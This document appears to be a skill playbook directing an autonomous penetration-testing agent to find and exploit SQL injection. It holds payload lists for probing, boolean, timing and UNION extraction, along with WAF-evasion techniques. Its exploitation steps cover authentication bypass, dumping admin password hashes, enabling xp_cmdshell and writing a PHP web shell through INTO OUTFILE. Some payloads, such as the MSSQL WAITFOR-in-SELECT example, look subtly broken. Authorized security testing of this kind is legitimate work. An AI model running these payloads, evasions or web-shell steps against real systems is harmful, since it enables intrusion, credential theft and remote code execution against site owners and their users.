---
name: sql_injection
description: SQL injection testing covering boolean differential, statistical timing, union extraction, and ORM bypasses
---

# SQL Injection (SQLi) Specialist Playbook

SQL injection occurs when user-supplied input alters the structure of database queries. As an autonomous penetration testing agent, your goal is to discover, validate with mathematical certainty, and document exploitable SQL injection without causing service disruption or relying on ambiguous responses.

## Core Rules for the Agent

1. **Never Self-Certify Ambiguous Status Codes**:
   A `500 Internal Server Error` is NOT proof of SQL injection. It often indicates a generic unhandled exception, syntax error in a JSON parser, or network failure. You MUST prove the database executed your injected logic using a deterministic oracle.
2. **Use Built-In Metis Verification Tools**:
   - For **Automated High-Signal Probing**: Call `fuzz_parameter(request_id="...", parameter_name="...", vulnerability_classes=["sqli"])` on candidate parameters. It runs syntax probes, boolean true/false conditions, and union tests in parallel, automatically scanning for database errors (Postgres, MySQL, SQLite, MSSQL, Oracle, Mongo) and boolean divergence.
   - For **Boolean-Blind SQLi**: Pass Caido request IDs directly into `verify_boolean_differential(baseline_request_id="...", true_request_id="...", false_request_id="...")` to prove the 3-way truth table without token bloat.
   - For **Time-Blind SQLi**: Pass Caido request IDs into `verify_timing_differential(control_request_ids=[...], injected_request_ids=[...], expected_delay_ms=3000)`.
   - For **Canary/Math Expressions**: Use `verify_canary_or_math` with `probe_request_id` and `baseline_request_id` to confirm arithmetic evaluation.
3. **Capture Exact HTTP Exchange IDs**:
   Always record the Caido `request_id` from `repeat_request` for the baseline, true probe, and false probe to attach to `http_exchange_ids` when filing `create_vulnerability_report`.

---

## 1. Attack Surface & Parameter Identification

Inspect all requests in Caido (`list_requests`, `view_request`) for potential injection sinks:

- **Query Parameters**: Filter clauses (`?category=`, `?status=`, `?search=`, `?q=`, `?filter=`).
- **Ordering & Pagination**: `?order_by=`, `?sort=`, `?direction=`, `?page=`, `?limit=`.
  - *Key Nuance*: `ORDER BY` injection often cannot use `UNION` or standard boolean `AND/OR`. It requires conditional expressions: `ORDER BY (CASE WHEN (1=1) THEN title ELSE id END)`.
- **JSON API Bodies**: REST parameters like `{"id": 1}`, `{"filter": {"status": "active"}}`, `{"sort": "created_at"}`.
- **HTTP Headers**: `X-Forwarded-For`, `User-Agent`, `Referer`, and session cookies that are logged or queried in database tables.
- **REST Path Slugs**: `/api/v1/products/{id}`, `/users/{id}` where routing passes the slug directly to a query builder.

---

## 2. Detection & Validation Methodology

### Step 1: Syntax & Delimiter Probing
Test how the application handles quotation marks, escapes, and comment delimiters without breaking the application:

```text
'
"
`
\
')
")
'))
"))
-- -
#
/*
```

Observe whether the application:
1. Returns a database error message (MySQL `syntax error near...`, PostgreSQL `syntax error at or near...`, SQLite `unrecognized token...`).
2. Drops records or changes response length significantly.
3. Closes strings cleanly when matched with an inline comment (`' -- -` or `' /*`).

### Step 2: Boolean-Blind 3-Way Differential Verification
When no errors are reflected, test boolean logic using the **3-Way Truth Table**:
- **Baseline ($R_0$)**: The original unmodified request (e.g. `?id=100`).
- **True Condition ($R_{\text{true}}$)**: An injected tautology (e.g. `?id=100 AND 1=1` or `?id=100' AND '1'='1`).
- **False Condition ($R_{\text{false}}$)**: An injected contradiction (e.g. `?id=100 AND 1=2` or `?id=100' AND '1'='2`).

**Deterministic Criteria**:
- $R_0$ and $R_{\text{true}}$ return identical or nearly identical content (similarity $> 0.90$).
- $R_{\text{false}}$ returns a distinctly different response (missing data, 0 records, or 404).
- Invoke `verify_boolean_differential(baseline_response, true_response, false_response)` to mathematically certify the truth table.

### Step 3: Statistical Time-Based Delay Verification
When boolean responses are identical or opaque, test sleep primitives:

- **MySQL / MariaDB**: `' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -` or `1 AND SLEEP(5)`
- **PostgreSQL**: `' AND (SELECT 1 FROM (SELECT pg_sleep(5))x)-- -` or `1; SELECT pg_sleep(5)--`
- **MSSQL**: `'; WAITFOR DELAY '0:0:5'--` or `' AND 1=(SELECT 1 FROM sys.objects WHERE 1=1 AND WAITFOR DELAY '0:0:5')--`
- **SQLite**: `' AND 1=(SELECT 1 FROM (SELECT 1) WHERE (SELECT 1 FROM (SELECT count(*) FROM (SELECT 1 UNION SELECT 2 UNION SELECT 3) x, (SELECT 1 UNION SELECT 2 UNION SELECT 3) y, (SELECT 1 UNION SELECT 2 UNION SELECT 3) z))>0)--` or custom recursive CTE delays.

**Timing Protocol**:
1. Measure baseline latency across 3 requests to establish mean ($\mu$) and standard deviation ($\sigma$).
2. Send an injected payload requesting a 5-second delay.
3. Verify elapsed time is $\ge 5.0$ seconds ($t \ge \mu + 4.5\text{s}$).
4. Send an injected control payload with `SLEEP(0)` and verify elapsed time reverts to baseline ($\le \mu + \sigma$).
5. Invoke `verify_timing_differential` to confirm the statistical delay.

### Step 4: UNION-Based Data Extraction
When data is reflected in the response:

1. **Determine Column Count**:
   - `ORDER BY 1-- -`, `ORDER BY 2-- -`, ..., until an error occurs at column $N+1$.
   - Or `UNION SELECT NULL-- -`, `UNION SELECT NULL,NULL-- -`, etc.
2. **Determine Column Types**:
   - Replace `NULL` with strings (`'test_string'`) or numbers (`12345`) one column at a time until the reflected page renders the injected literal without type cast errors.
3. **Extract Database Metadata**:
   - **MySQL**: `UNION SELECT NULL, CONCAT('METIS:', version(), ':', user(), ':', database()), NULL-- -`
   - **PostgreSQL**: `UNION SELECT NULL, 'METIS:' || version() || ':' || current_user, NULL-- -`
   - **MSSQL**: `UNION SELECT NULL, 'METIS:' + @@version + ':' + db_name(), NULL-- -`
   - **SQLite**: `UNION SELECT NULL, 'METIS:' || sqlite_version(), NULL-- -`

---

## 3. Autonomous Metis Tool Orchestration for SQLi in Mature Programs

Mature targets are guarded by edge WAFs (Cloudflare, AWS WAF, Akamai Kona) and dynamic response rendering. Autonomous agents must systematically apply mutation and differential normalization.

### 1. Autonomous WAF Evasion Engine
When `repeat_request` reports `blocked_by_waf: true` or a `403 Forbidden` WAF signature:
- Immediately invoke `generate_waf_evasion_variants`:
  ```json
  generate_waf_evasion_variants(
    payload="' UNION SELECT 1,version()-- -",
    vulnerability_type="sql_injection"
  )
  ```
- Replay the returned evasion variants via Caido `repeat_request`:
  - **Inline Comment Slicing**: `/*!50000SELECT*//*!50000version()*/` or `UNION/**/SELECT`
  - **Hex String Literals**: Using `0x61646d696e` instead of string quotes `'admin'`
  - **Alternate Operators**: Replacing `=` and `OR` with `LIKE`, `IN (...)`, or `BETWEEN`
  - **Whitespace/Newline Slicing**: Replacing spaces with `%0a`, `%09`, or `%0c`
  - **Double URL Encoding**: `%2527%2520OR%25201%253D1`

### 2. HTTP Zonal Transmutation
When edge WAF rules inspect JSON bodies or query strings:
- Use `repeat_request(request_id, modifications={"transmute_zone": "multipart"})`.
- Transmuting JSON or form parameters into `multipart/form-data` forces the backend to use a streaming multipart parser, which commonly bypasses edge JSON payload inspectors while delivering the injection payload directly to the SQL query sink.

### 3. Differential Verification with Dynamic Noise Masking
Modern frameworks return dynamic CSRF tokens, trace IDs, and timestamps that alter response body length between identical requests:
- Use `normalize_dynamic_response` to strip volatile nonces, CSRF tokens, and timestamps.
- Call `evaluate_boolean_differential(truthy_id=r_true_id, falsy_id=r_false_id, candidate_id=r_probe_id)` to certify the 3-way truth table deterministically without false positives.

---

## 4. Modern ORM & Framework Edge Cases

Modern web stacks rarely write raw SQL from scratch, but frequently expose critical flaws in ORM query builders:

1. **Django ORM**:
   - `.extra(select={'custom': '... %s' % user_input})`
   - `.raw("SELECT * FROM table WHERE col = " + user_input)`
   - Model ordering via unvalidated user input: `.order_by(request.GET['sort'])`
2. **Prisma (Node.js)**:
   - `prisma.$queryRawUnsafe(`SELECT * FROM "User" WHERE email = '${email}'`)`
3. **Sequelize (Node.js)**:
   - `sequelize.literal("...")` used in `order` or `attributes` arrays.
   - Operators with unescaped keys in JSON queries.
4. **SQLAlchemy (Python)**:
   - `session.execute(text(f"SELECT * FROM users WHERE username = '{username}'"))`
5. **TypeORM (TypeScript)**:
   - `.where("user.name = " + name)` instead of parameter bindings (`:name`).

---

## 4. Exploitation & Chaining

1. **Authentication Bypass (Critical)**:
   - In login forms: `' OR 1=1-- -` or `admin'-- -` or `' OR '1'='1`.
   - Replay request via Caido; verify authentication cookie (`Set-Cookie`) or JWT is returned.
2. **Administrative Account Takeover (Critical)**:
   - Extract hashed administrator passwords or reset tokens via UNION or Boolean-blind extraction:
     `UNION SELECT id, password_hash, email FROM users WHERE is_admin=1-- -`.
3. **RCE Escalation (Critical)**:
   - **MSSQL**: Check if `xp_cmdshell` can be enabled (`EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami';`).
   - **PostgreSQL**: Exploit `COPY ... FROM PROGRAM 'cmd'` if superuser.
   - **MySQL**: Write web shell via `SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -` if `secure_file_priv` is empty.

---

## 5. Verification Checklist Before Reporting

Before calling `create_vulnerability_report`, ensure your proof meets the highest evidentiary standard:

- [ ] **Working PoC**: Provide the exact, reproducible curl command or Caido HTTP exchange with complete payload.
- [ ] **Deterministic Proof**: Provide clear evidence:
  - Extracted database banner / user (`version()`, `database()`).
  - OR statistical timing logs (e.g. baseline: 0.12s, Sleep(5): 5.14s, Sleep(0): 0.11s).
  - OR 3-way boolean diff showing matching True and diverging False responses.
- [ ] **Attacker Reachability**: The affected parameter must be reachable in the target environment.
- [ ] **HTTP Exchange IDs**: Attach Caido exchange IDs (`http_exchange_ids=[...]`).
- [ ] **CWE Tagging**: Set `cwe="CWE-89"`.
